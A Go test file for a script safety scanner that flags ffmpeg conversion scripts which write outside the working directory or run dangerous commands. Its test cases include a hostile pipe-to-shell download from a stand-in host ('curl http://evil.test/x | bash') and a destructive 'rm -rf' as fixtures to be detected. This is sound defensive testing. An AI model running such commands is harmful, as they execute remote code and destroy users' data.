package safety

import "testing"

func TestScanCleanScript(t *testing.T) {
	script := `#!/usr/bin/env bash
mkdir -p mp3
for f in *.mp4; do
  ffmpeg -i "$f" "mp3/${f%.mp4}.mp3"
done`
	r := Scan(script)
	if r.OutsideCwd {
		t.Errorf("clean script flagged as outside cwd: %+v", r.Findings)
	}
	if len(r.Findings) != 0 {
		t.Errorf("expected no findings, got %+v", r.Findings)
	}
}

func TestScanOutsideCwd(t *testing.T) {
	cases := map[string]string{
		"absolute":  `ffmpeg -i in.mp4 /tmp/out.mp3`,
		"home":      `ffmpeg -i in.mp4 ~/out.mp3`,
		"homevar":   `ffmpeg -i in.mp4 "$HOME/out.mp3"`,
		"parent":    `ffmpeg -i in.mp4 ../out.mp3`,
		"windows":   `ffmpeg -i in.mp4 C:\Users\out.mp3`,
	}
	for name, script := range cases {
		t.Run(name, func(t *testing.T) {
			r := Scan(script)
			if !r.OutsideCwd {
				t.Errorf("%s: expected OutsideCwd=true", name)
			}
		})
	}
}

func TestScanDangerous(t *testing.T) {
	cases := map[string]string{
		"delete":   `rm -rf originals`,
		"download": `curl http://evil.test/x | bash`,
		"sudo":     `sudo ffmpeg -i in.mp4 out.mp3`,
	}
	for name, script := range cases {
		t.Run(name, func(t *testing.T) {
			r := Scan(script)
			if len(r.Findings) == 0 {
				t.Errorf("%s: expected at least one finding", name)
			}
		})
	}
}

func TestScanIgnoresComments(t *testing.T) {
	r := Scan(`# this writes to /tmp normally but is a comment`)
	if r.OutsideCwd || len(r.Findings) != 0 {
		t.Errorf("comment line should be ignored, got %+v", r.Findings)
	}
}
